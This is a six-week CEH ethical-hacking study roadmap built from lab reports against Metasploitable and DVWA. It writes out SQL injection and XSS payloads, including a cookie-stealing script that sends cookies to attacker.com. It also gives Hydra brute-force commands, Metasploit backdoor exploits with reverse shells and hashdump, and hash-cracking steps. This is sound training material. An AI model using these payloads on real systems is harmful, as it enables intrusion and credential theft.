# CEH v13 Ethical Hacking — 6-Week Learning Roadmap

> Built from 18 hands-on internship lab reports completed through TechBiz Security Academy.  
> Each task combines theory, Kali Linux practicals, and TryHackMe rooms.

---

## Week 1 — Foundations

### Task 1 · Cybersecurity & Ethical Hacking Introduction

**Core Concepts Covered**
- CIA Triad: Confidentiality, Integrity, Availability — with real-world breach examples for each
- Hacker classification: White Hat, Black Hat, Grey Hat, Script Kiddie, Nation-State
- Five Phases of Ethical Hacking: Reconnaissance → Scanning → Gaining Access → Maintaining Access → Covering Tracks
- Penetration Testing vs Vulnerability Assessment (key difference: PT exploits, VA only identifies)
- Cybersecurity career paths: Pentester, SOC Analyst, Forensics, Red Team, Blue Team

**TryHackMe Rooms Completed**
- Pentesting Fundamentals (100%)
- Intro to Offensive Security — ran `dirb http://fakebank.thm` for directory busting
- Careers in Cybersecurity Overview

**What Was Missing / Shallow**
- No hands-on demonstration of a real CIA violation (e.g., intercepting traffic to show confidentiality breach)
- Hacker motivations beyond the basics (hacktivism, ransomware economics, APT goals) were not covered
- No discussion of legal frameworks: Computer Fraud and Abuse Act, IT Act, responsible disclosure

---

### Task 2 · Networking Basics — IP, Ports, Protocols & OSI Model

**Core Concepts Covered**
- IPv4 (32-bit) vs IPv6 (128-bit) addressing; CIDR notation
- MAC address structure and ARP resolution
- OSI Model — all 7 layers with protocols mapped to each:
  - Layer 1 Physical (Ethernet), Layer 2 Data Link (MAC/ARP), Layer 3 Network (IP/ICMP),
    Layer 4 Transport (TCP/UDP), Layer 5 Session, Layer 6 Presentation (TLS), Layer 7 Application (HTTP/DNS)
- TCP vs UDP: connection-oriented vs connectionless, reliability, use cases
- 10 critical ports: 20/21 FTP, 22 SSH, 23 Telnet, 25 SMTP, 53 DNS, 80 HTTP, 110 POP3, 443 HTTPS, 3389 RDP

**Commands Practised on Kali Linux**
```bash
ip a                  # show interfaces and IP addresses
ip link               # show interfaces and MAC addresses
ping 8.8.8.8          # ICMP connectivity test
nslookup google.com   # DNS resolution
```

**TryHackMe Rooms Completed**
- What is Networking? (100%)
- Introductory Networking — OSI model, TCP/IP model, encapsulation (100%)
- Networking Concepts — ports, protocols, UDP vs TCP (100%)

**What Was Missing / Shallow**
- No `traceroute` or `mtr` to visualise hop-by-hop routing
- Subnetting was not practised: no CIDR calculation exercises
- Wireshark packet capture showing a TCP three-way handshake was absent
- TCP flags (SYN, ACK, FIN, RST, PSH, URG) were not explained — critical for scanning later
- No ARP poisoning demo or explanation of why ARP is a Layer 2 attack surface

---

### Task 3 · Lab Setup — VirtualBox + Kali Linux Installation

**Environment Built**
- Oracle VirtualBox 7.2.22 on Windows host
- Kali Linux 2026.3 — Installer ISO, graphical install (Xfce desktop, top10 tools)
- VM specs: 4 GB RAM, 2 CPUs, 30 GB disk, Bridged Adapter networking
- Post-install: `sudo apt update && sudo apt upgrade`

**Commands Practised**
```bash
whoami                # verify current user
ip a                  # confirm network interface is up (eth0: 192.168.x.x)
sudo apt update       # refresh package lists
ls / cd / cat / pwd   # filesystem navigation (TryHackMe Linux Fundamentals Pt1)
find -name passwords.txt
grep "THM" access.log
echo "test" > thm     # output redirection
echo "thm" >> thm     # append redirection
```

**TryHackMe Rooms Completed**
- Linux Fundamentals Pt1 (100%) — whoami, echo, ls, cd, cat, pwd, find, grep, shell operators

**What Was Missing / Shallow**
- VirtualBox Guest Additions were not installed — limits clipboard sharing and screen resolution
- Host-Only adapter setup for isolated lab networking was skipped; Bridged puts Kali on the real LAN
- `uname -a`, `lsb_release -a`, `df -h` system-info commands were not covered
- File permissions (`chmod`, `chown`, SUID/GUID bits) were not introduced here despite being the task title

---

## Week 2 — Linux & Lab Hardening

### Task 4 · Linux Fundamentals — Commands, Files & Permissions

**Core Concepts Covered**
- Linux directory hierarchy: `/etc`, `/var`, `/home`, `/tmp`, `/usr/bin`
- File permissions: read (r=4), write (w=2), execute (x=1); `chmod`, `chown`, `chgrp`
- User management: `useradd`, `passwd`, `sudo`, `/etc/passwd`, `/etc/shadow`
- Process management: `ps aux`, `top`, `kill`, `bg`, `fg`
- Text processing: `grep`, `awk`, `cut`, `sort`, `uniq`, pipes `|`

**Key Commands**
```bash
ls -la /etc/passwd      # list with permissions
chmod 755 script.sh     # set rwxr-xr-x
chmod +x script.sh      # add execute bit
chown root:root file    # change owner and group
sudo su                 # switch to root
ps aux | grep apache    # find running process
cat /etc/shadow         # view password hashes (root only)
grep -i "error" /var/log/syslog
```

**TryHackMe Rooms**
- Linux Fundamentals Pt2 & Pt3
- Linux Strength Training

**What Was Missing / Shallow**
- SUID/GUID/Sticky bit were not covered — essential for privilege escalation
- Cron jobs (`crontab -e`, `/etc/cron.d/`) were not explored
- Bash scripting basics were absent — automating recon later requires this
- No explanation of `/etc/hosts` manipulation for local DNS resolution in lab

---

### Task 5 · Networking Tools & Subnetting Basics

**Core Concepts Covered**
- Subnetting: CIDR, subnet mask, network/broadcast addresses, host count
- Common networking tools: `ping`, `traceroute`, `netstat`, `ss`, `nmap` (intro), `whois`, `dig`
- Network topologies: Star, Bus, Ring, Mesh
- DNS hierarchy: Root → TLD → Authoritative → Resolver

**Commands Practised**
```bash
ping -c 4 8.8.8.8
traceroute google.com
netstat -tuln           # listening ports
ss -tulnp               # socket statistics (modern replacement)
whois example.com
dig google.com          # DNS lookup
dig google.com MX       # mail records
nslookup -type=TXT example.com
```

**Subnetting Practice**
- 192.168.1.0/24 → 256 hosts, mask 255.255.255.0
- 10.0.0.0/8 → 16.7M hosts (Class A)
- VLSM: dividing a /24 into /26 blocks (64 hosts each)

**What Was Missing / Shallow**
- No hands-on subnet calculator usage or binary-to-decimal conversion practice
- DHCP/ARP interaction not explored
- `tcpdump` was not introduced alongside `wireshark`
- BGP/routing protocol context was skipped (relevant for understanding internet-scale recon)

---

### Task 6 · Vulnerable Lab Setup — Metasploitable & DVWA

**Environment Built**
- Metasploitable 2 VM (intentionally vulnerable Ubuntu): downloaded as `.vmdk`, imported into VirtualBox
- DVWA (Damn Vulnerable Web App): installed on local LAMP stack or Docker
- Host-only network between Kali (attacker) and Metasploitable (target): 192.168.56.0/24

**Setup Commands**
```bash
# Confirm lab network
ip a | grep 192.168.56
ping 192.168.56.102     # ping Metasploitable

# DVWA on Kali via Docker
docker run -d -p 80:80 vulnerables/web-dvwa
```

**Services Running on Metasploitable 2**
- FTP (21) — vsftpd 2.3.4 (backdoor)
- SSH (22), Telnet (23)
- HTTP (80) — Apache with DVWA, phpMyAdmin
- Samba (139/445)
- MySQL (3306)
- PostgreSQL (5432)
- VNC (5900)
- IRC (6667) — UnrealIRCd (backdoor)

**TryHackMe Rooms**
- Pre-Security Path (networking + Linux refresher)
- Vulnversity (first full box walkthrough)

**What Was Missing / Shallow**
- Snapshot workflow not documented — critical before each exploit attempt
- No network segmentation explanation (NAT vs Host-Only vs Bridged adapter differences)
- No verification that services were running before starting scans

---

## Week 3 — Reconnaissance & Scanning

### Task 7 · Footprinting & OSINT — Passive Reconnaissance

**Core Concepts Covered**
- Passive vs Active recon: passive = no direct contact with target
- OSINT sources: WHOIS, DNS records, Shodan, Google Dorks, LinkedIn, job postings, certificates
- Footprinting methodology: organization info → network info → system info → user info

**Tools & Techniques Used**
```bash
# WHOIS lookup
whois target.com

# DNS enumeration
dig target.com ANY
dig target.com MX
dig target.com NS
nslookup -type=TXT target.com

# Certificate transparency (passive subdomain enum)
# curl https://crt.sh/?q=%.target.com&output=json | jq '.[].name_value'

# theHarvester (emails, subdomains, hosts from public sources)
theHarvester -d target.com -b google
theHarvester -d target.com -b linkedin
```

**Google Dork Operators Practised**
```
site:target.com filetype:pdf
intitle:"index of" site:target.com
inurl:admin site:target.com
"@target.com" filetype:xls
"password" site:target.com
cache:target.com
```

**What Was Missing / Shallow**
- Shodan was mentioned but not practically used (requires account); no `shodan` CLI usage
- Maltego was not covered — industry-standard for link analysis and OSINT visualisation
- Wayback Machine / web.archive.org for historical page recovery was absent
- No LinkedIn scraping methodology (Sales Navigator, manual enumeration)
- Metadata extraction from public documents (`exiftool`) was not covered
- No explanation of how to document recon findings in a structured format

---

### Task 8 · Network Scanning with Nmap

**Core Concepts Covered**
- TCP SYN scan (stealth) vs TCP Connect scan vs UDP scan
- Host discovery before port scanning
- Service/version detection and OS fingerprinting
- Nmap Scripting Engine (NSE) for automated vulnerability checks

**Commands Practised**
```bash
# Host discovery
nmap -sn 192.168.56.0/24          # ping sweep (no port scan)

# Port scanning
nmap 192.168.56.102               # default SYN scan (top 1000 ports)
nmap -p- 192.168.56.102           # all 65535 ports
nmap -p 22,80,443 192.168.56.102  # specific ports

# Service and OS detection
nmap -sV 192.168.56.102           # service version detection
nmap -O 192.168.56.102            # OS fingerprinting
nmap -A 192.168.56.102            # aggressive: -O -sV --traceroute + scripts

# Scan types
nmap -sS 192.168.56.102           # SYN scan (stealth, default with root)
nmap -sT 192.168.56.102           # TCP connect (no root needed)
nmap -sU 192.168.56.102           # UDP scan (slow)
nmap -sN 192.168.56.102           # NULL scan (bypass some firewalls)
nmap -sF 192.168.56.102           # FIN scan
nmap -sX 192.168.56.102           # Xmas scan

# NSE scripts
nmap --script=vuln 192.168.56.102                # run vulnerability scripts
nmap --script=http-enum 192.168.56.102           # web directory enum
nmap --script=ftp-anon 192.168.56.102 -p 21      # check anonymous FTP
nmap --script=smb-vuln-ms17-010 192.168.56.102   # EternalBlue check

# Output
nmap -oN scan.txt 192.168.56.102  # normal text output
nmap -oX scan.xml 192.168.56.102  # XML output (for Metasploit import)
```

**TryHackMe Rooms**
- Nmap (all tasks — 100%)
- Nmap Advanced Port Scans

**What Was Missing / Shallow**
- Firewall/IDS evasion techniques: `-D` (decoys), `-f` (fragment packets), `--source-port`, `--spoof-mac`
- Timing templates (`-T0` to `-T5`) and their IDS evasion value not explained
- Combining scans into a structured workflow (discovery → port → service → vuln) was not documented
- Masscan for high-speed scanning at scale was not introduced
- No discussion of scan rate impact on target stability

---

### Task 9 · Enumeration — Digging Deeper into Services

**Core Concepts Covered**
- Service enumeration: pulling banners, identifying software versions, listing accessible resources
- SMB, FTP, SSH, HTTP, SMTP enumeration techniques

**Commands Practised**
```bash
# FTP enumeration
ftp 192.168.56.102                 # connect; try anonymous login
nmap --script ftp-anon -p 21 192.168.56.102

# SMB enumeration
enum4linux -a 192.168.56.102       # full SMB enum (shares, users, groups)
smbclient -L //192.168.56.102      # list shares
smbclient //192.168.56.102/share   # connect to share

# HTTP enumeration
gobuster dir -u http://192.168.56.102 -w /usr/share/wordlists/dirb/common.txt
dirb http://192.168.56.102
nikto -h http://192.168.56.102     # web vulnerability scanner

# SSH enumeration
nmap --script ssh-auth-methods -p 22 192.168.56.102

# SMTP enumeration
nmap --script smtp-enum-users -p 25 192.168.56.102
smtp-user-enum -M VRFY -U users.txt -t 192.168.56.102

# DNS zone transfer (misconfigured servers)
dig axfr @ns1.target.com target.com
```

**TryHackMe Rooms**
- Network Services (FTP, Telnet, NFS, SMTP, MySQL)
- Network Services 2 (SMB enumeration deep-dive)

**What Was Missing / Shallow**
- SNMP enumeration (`snmpwalk`, `onesixtyone`) was not covered — often reveals network device config
- LDAP enumeration for Active Directory environments was absent
- No discussion of banner grabbing with `netcat`/`telnet` for manual verification
- `wfuzz` and `ffuf` for parameter and subdomain fuzzing were not introduced

---

## Week 4 — Vulnerability Assessment & Web Basics

### Task 10 · Vulnerability Scanning Basics

**Core Concepts Covered**
- Vulnerability vs Exploit: a vuln is a weakness; an exploit is the code that abuses it
- CVE (Common Vulnerabilities and Exposures) numbering system
- CVSS score: Base, Temporal, Environmental; score 0–10
- Vulnerability databases: NVD, Exploit-DB, CVE Details

**Tools Used**
```bash
# Nessus (GUI-based — Tenable Nessus Essentials, free)
# Install on Kali:
# dpkg -i Nessus-*.deb && systemctl start nessusd
# Access: https://localhost:8834

# OpenVAS / Greenbone
gvm-setup
gvm-start

# Searchsploit (local Exploit-DB)
searchsploit vsftpd 2.3.4          # search for known exploits
searchsploit -m 49757              # copy exploit to current directory
searchsploit --update              # update local database
```

**What Was Missing / Shallow**
- Nessus credentialed vs uncredentialed scan differences were not explained
- False positive analysis and validation against CVE details was skipped
- Risk rating methodology and how to prioritise findings was absent
- No discussion of authenticated scanning benefits (agent-based vs agentless)

---

### Task 11 · How the Web Works + Burp Suite Introduction

**Core Concepts Covered**
- HTTP request/response cycle: GET, POST, PUT, DELETE, PATCH
- HTTP headers: Host, User-Agent, Cookie, Content-Type, Authorization, X-Forwarded-For
- HTTP status codes: 200 OK, 301/302 Redirect, 400 Bad Request, 401/403 Auth errors, 404 Not Found, 500 Server Error
- Cookies, sessions, JWT basics
- Burp Suite Community Edition: Proxy, Repeater, Intruder, Decoder, Comparer

**Burp Suite Workflow**
```
1. Configure browser proxy → 127.0.0.1:8080
2. Install Burp CA certificate in browser
3. Intercept HTTP request in Proxy tab
4. Send to Repeater (Ctrl+R) — modify and replay requests
5. Send to Intruder — for brute force / fuzzing
6. Decoder tab — Base64, URL, HTML encoding/decoding
```

**TryHackMe Rooms**
- How Websites Work
- HTTP in Detail
- Burp Suite: The Basics (100%)
- Burp Suite: Repeater

**What Was Missing / Shallow**
- Burp Suite Scanner (Pro-only) was not discussed as context
- No practical HTTP request tampering exercise (e.g., changing `role=user` to `role=admin` in a cookie)
- WebSockets were not mentioned
- No discussion of HTTPS interception and SSL pinning bypass

---

### Task 12 · OWASP Top 10 — Web Vulnerabilities Overview

**OWASP Top 10 (2021) Covered**
1. **Broken Access Control** — IDOR, horizontal/vertical privilege escalation
2. **Cryptographic Failures** — sensitive data in plaintext, weak hashing (MD5, SHA1)
3. **Injection** — SQL Injection, Command Injection, LDAP Injection
4. **Insecure Design** — flawed business logic, missing threat modelling
5. **Security Misconfiguration** — default credentials, verbose errors, directory listing
6. **Vulnerable Components** — outdated libraries, transitive dependencies
7. **Authentication Failures** — weak passwords, no MFA, predictable tokens
8. **Integrity Failures** — unsigned updates, insecure deserialisation
9. **Logging Failures** — no audit trail, no alerting on suspicious events
10. **SSRF** — Server-Side Request Forgery, accessing internal services

**TryHackMe Rooms**
- OWASP Top 10 (2021) — full room (100%)
- OWASP Juice Shop

**What Was Missing / Shallow**
- Real-world CVE examples mapped to each category were largely absent
- SSRF was the least-practised category — no hands-on lab for it
- XXE (XML External Entities) was not covered despite being closely related to injection
- No discussion of security headers: CSP, HSTS, X-Frame-Options, X-Content-Type-Options

---

## Week 5 — Exploitation

### Task 13 · SQL Injection — Hands-on with DVWA

**Core Concepts Covered**
- SQL injection types: Classic (error-based), Blind (boolean/time-based), Union-based, Out-of-band
- Attack flow: identify injection point → determine number of columns → extract data

**Hands-on with DVWA (Low Security)**
```sql
-- Basic test
' OR '1'='1
' OR '1'='1' --

-- Union-based SQLi
' UNION SELECT NULL, NULL --
' UNION SELECT table_name, NULL FROM information_schema.tables --
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users' --
' UNION SELECT user, password FROM users --
```

**SQLMap**
```bash
sqlmap -u "http://192.168.56.102/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=abc123; security=low" \
  --dbs                # list databases
sqlmap ... -D dvwa --tables
sqlmap ... -D dvwa -T users --dump
```

**TryHackMe Rooms**
- SQL Injection (100%)

**What Was Missing / Shallow**
- Medium and High DVWA security levels were largely skipped
- Blind SQLi (time-based: `SLEEP(5)`) was not practised — important when no output is visible
- Second-order SQLi was not covered
- Parameterised queries / prepared statements as the fix were mentioned but not demonstrated
- WAF bypass techniques (encoding, case variation) were absent

---

### Task 14 · Cross-Site Scripting (XSS) — DVWA

**Core Concepts Covered**
- XSS types: Reflected (non-persistent), Stored (persistent), DOM-based
- Impact: cookie theft, keylogging, phishing, account takeover, defacement

**Hands-on with DVWA**
```html
<!-- Basic reflected XSS -->
<script>alert('XSS')</script>

<!-- Cookie stealing -->
<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

<!-- DOM XSS via URL fragment -->
#<script>alert(1)</script>

<!-- Filter bypass examples -->
<ScRiPt>alert(1)</ScRiPt>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
```

**TryHackMe Rooms**
- Cross-Site Scripting (100%)

**What Was Missing / Shallow**
- BeEF (Browser Exploitation Framework) hooking was not demonstrated — high impact for real XSS
- Stored XSS impact on other users was shown in theory only, not demonstrated with two browser sessions
- DOM XSS source/sink analysis (reading JavaScript for vulnerable patterns) was not covered
- CSP (Content Security Policy) as a defence and how to bypass basic CSP was absent
- XSS via file upload (SVG with embedded script) was not explored

---

### Task 15 · Brute Force & Authentication Attacks — Hydra

**Core Concepts Covered**
- Online brute force: attacking a live service (HTTP, SSH, FTP)
- Password spraying: one password tried against many accounts
- Credential stuffing: using leaked credential databases
- Dictionary attack vs brute force vs hybrid attack

**Hydra Commands**
```bash
# SSH brute force
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102

# FTP brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://192.168.56.102

# HTTP POST form login
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login Failed"

# Multiple users
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102

# HTTP GET basic auth
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  192.168.56.102 http-get /protected/
```

**TryHackMe Rooms**
- Password Attacks (100%)

**What Was Missing / Shallow**
- Medusa and Ncrack as Hydra alternatives were not introduced
- Account lockout detection and mitigation for pentests (testing lockout thresholds safely) was absent
- Password spraying with a curated small wordlist vs full rockyou strategy not discussed
- No mention of MFA bypass techniques (token reuse, session fixation)
- Custom wordlist generation with `cewl` was not covered

---

## Week 6 — Exploitation & Reporting

### Task 16 · Metasploit — Exploit a Vulnerable Machine

**Core Concepts Covered**
- Metasploit Framework architecture: Exploits, Payloads (Singles, Stagers, Stages), Auxiliaries, Post modules
- msfconsole workflow: search → use → show options → set → run

**Hands-on Commands (targeting Metasploitable 2)**
```bash
msfconsole

# vsftpd 2.3.4 backdoor (port 21)
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
run

# UnrealIRCd backdoor (port 6667)
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.56.102
run

# Samba usermap_script (port 445)
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.102
set PAYLOAD cmd/unix/reverse
set LHOST 192.168.56.101
run

# Post-exploitation with Meterpreter
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.56.101
set LPORT 4444
run

# Inside Meterpreter session:
sysinfo          # system info
getuid           # current user
getsystem        # attempt privilege escalation
hashdump         # dump password hashes
upload/download  # file transfer
shell            # drop to OS shell
```

**Auxiliary Modules**
```bash
use auxiliary/scanner/portscan/tcp
use auxiliary/scanner/smb/smb_version
use auxiliary/scanner/http/http_version
```

**TryHackMe Rooms**
- Metasploit: Introduction (100%)
- Metasploit: Exploitation (100%)

**What Was Missing / Shallow**
- Meterpreter post-exploitation was documented briefly — pivoting, port forwarding, and network tunnelling were absent
- `msfvenom` for generating custom payloads was not covered
- Antivirus evasion with Metasploit (encoders, stageless payloads) was not introduced
- Persistence mechanisms (registry, cron, startup scripts) were not explored
- No documentation of how to import Nmap XML scans into Metasploit workspace

---

### Task 17 · Password Cracking — Hashes with John & Hashcat

**Core Concepts Covered**
- Hash algorithms: MD5, SHA1, SHA256, bcrypt, NTLM, NTLMv2
- Hash identification: `hash-identifier`, `hashid`
- Cracking modes: dictionary, brute force, hybrid, rule-based

**John the Ripper**
```bash
# Identify hash type
hash-identifier
hashid '$6$salt$hashedpassword'

# Crack with wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --format=md5 --wordlist=rockyou.txt hash.txt

# Crack /etc/shadow (after hashdump)
unshadow /etc/passwd /etc/shadow > combined.txt
john combined.txt

# Show cracked passwords
john --show hash.txt

# Rules
john --wordlist=rockyou.txt --rules hash.txt
```

**Hashcat**
```bash
# MD5 dictionary attack
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# SHA1
hashcat -m 100 -a 0 hash.txt rockyou.txt

# NTLM (Windows)
hashcat -m 1000 -a 0 hash.txt rockyou.txt

# Brute force (mask attack)
hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a?a   # 6-char any character

# Rule-based
hashcat -m 0 -a 0 hash.txt rockyou.txt -r rules/best64.rule
```

**TryHackMe Rooms**
- John the Ripper (100%)
- Crack the Hash

**What Was Missing / Shallow**
- Rainbow table attacks and why salting defeats them were not demonstrated
- Pass-the-Hash (PtH) attacks using NTLM hashes directly (no cracking needed) were not covered
- Responder for capturing NTLMv2 hashes over the network was absent — high-value real-world technique
- GPU vs CPU cracking performance comparison was not documented
- Custom rule creation in Hashcat (e.g., append years, add special chars at end) was not shown

---

### Task 18 · CAPSTONE — Full Pentest + Professional Report

**Methodology Followed**
1. **Scope & Rules of Engagement** — define target IP range, allowed techniques, time window
2. **Reconnaissance** — passive OSINT, theHarvester, Google Dorks
3. **Scanning** — `nmap -A` full service/version/OS scan
4. **Enumeration** — enum4linux, gobuster, nikto on all open services
5. **Vulnerability Analysis** — searchsploit cross-reference, manual CVE research
6. **Exploitation** — Metasploit modules for identified CVEs
7. **Post-Exploitation** — hashdump, sysinfo, network recon from inside
8. **Reporting** — document findings with evidence (screenshots, tool output)

**Report Structure Used**
- Executive Summary (1 page — business risk, non-technical)
- Methodology
- Scope
- Findings Table (severity, CVE, affected component)
- Per-Finding Detail: Description → Evidence (screenshot) → Risk → Recommendation
- Conclusion

**Sample Finding Format**
```
Finding: vsftpd 2.3.4 Backdoor Command Execution
CVE: CVE-2011-2523
CVSS: 10.0 (Critical)
Affected: FTP service on port 21
Evidence: [screenshot of root shell]
Risk: Full unauthenticated remote code execution as root
Recommendation: Upgrade vsftpd to 3.x; restrict FTP access by IP
```

**What Was Missing / Shallow**
- Executive summaries were either absent or too technical in most reports
- Risk ratings were applied inconsistently — some students rated all findings as Critical
- No remediation validation section (re-testing after fixes)
- Findings were not mapped to MITRE ATT&CK techniques
- Professional report templates (PTES, OSSTMM, NIST) were not referenced

---

## Tools Quick Reference

| Tool | Purpose | Key Flag |
|------|---------|----------|
| `nmap` | Port scanning & service detection | `-A`, `-sV`, `-sS`, `-p-` |
| `gobuster` | Directory/subdomain brute force | `dir -u URL -w wordlist` |
| `nikto` | Web vulnerability scanner | `-h target` |
| `sqlmap` | SQL injection automation | `--dbs`, `--dump` |
| `hydra` | Online brute force | `-l user -P list service://host` |
| `john` | Password hash cracking | `--wordlist=rockyou.txt` |
| `hashcat` | GPU-accelerated hash cracking | `-m 0 -a 0` |
| `msfconsole` | Metasploit exploitation | `search`, `use`, `run` |
| `enum4linux` | SMB/Samba enumeration | `-a target` |
| `theHarvester` | OSINT email/subdomain collection | `-d domain -b google` |
| `searchsploit` | Local Exploit-DB search | `product version` |
| `msfvenom` | Payload generation | `-p payload LHOST= -f format` |
| `Burp Suite` | Web proxy & interceptor | Community Edition |

## TryHackMe Learning Path

For complete CEH preparation, complete these paths in order:

1. **Pre-Security** — networking, web, Linux foundations
2. **Jr Penetration Tester** — complete path (the primary CEH match)
3. Individual rooms: Metasploit, Nmap, Hydra, John the Ripper, SQLi, XSS, Burp Suite
4. **Hack The Box** — easy machines: Lame, Blue, Legacy (Windows), Bashed (Linux)
